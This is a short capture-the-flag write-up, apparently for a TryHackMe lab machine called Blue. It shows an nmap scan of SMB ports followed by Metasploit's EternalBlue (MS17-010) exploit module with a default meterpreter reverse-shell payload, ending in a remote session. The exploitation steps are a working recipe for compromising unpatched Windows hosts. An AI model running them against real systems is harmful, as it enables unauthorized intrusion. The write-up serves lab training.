# BLUE
Machine name: Blue | level: Easy | Type: CTF
## INTRODUCTION 
This Machine contains vulnerability the MS17-010 security patch missing. Challenge is to find the users flags in the machine.
## Step 1 : INFORMATION GATHERING
### nmap
nmap -sV -sC -p- <target ip> --open 
```
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-10 04:10 EDT
Nmap scan report for <target ip>
Host is up (0.41s latency).
Not shown: 65250 closed tcp ports (reset), 272 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds  Windows Server 2012 R2 Datacenter 9600 microsoft-ds
```

![Nmap Scan Results](img/Scan.png)
## Step 2 : ENUMERATION
### Searching on Web to get known vulnerabilities.
![Searching for Vulnerabilities](img/SearchingForServiceVuln.png)

## Step3 : EXPLOITATION 
### Metasploit
msfconsole
```
[*] Starting persistent handler(s)...
msf >
```
search eternal blue
```
msf > search eternal blue

Matching Modules
================

   #   Name                                           Disclosure Date  Rank     Check  Description
   -   ----                                           ---------------  ----     -----  -----------
   0   exploit/windows/smb/ms17_010_eternalblue       2017-03-14       average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
```

use exploit/windows/smb/ms17_010_eternalblue  \
options
```
[*] No payload configured, defaulting to windows/x64/meterpreter/reverse_tcp
msf exploit(windows/smb/ms17_010_eternalblue) > options

Module options (exploit/windows/smb/ms17_010_eternalblue):

   Name           Current Setting  Required  Description
   ----           ---------------  --------  -----------
   RHOSTS                          yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basi
                                             cs/using-metasploit.html
```
![Setting the Exploit](img/settheexploit.png)  \
run command "set rhost <target ip>"
```
msf exploit(windows/smb/ms17_010_eternalblue) > set rhost <target ip>
rhost => <target ip>
```
run the command "exploit" or "run"  \
now we get the meterpreter session  \
![Meterpreter Session](img/Meterpreter.png)  \
search for the file "flag.txt"  \

###"This write-up is for educational purposes only and was performed in an authorized TryHackMe lab environment."
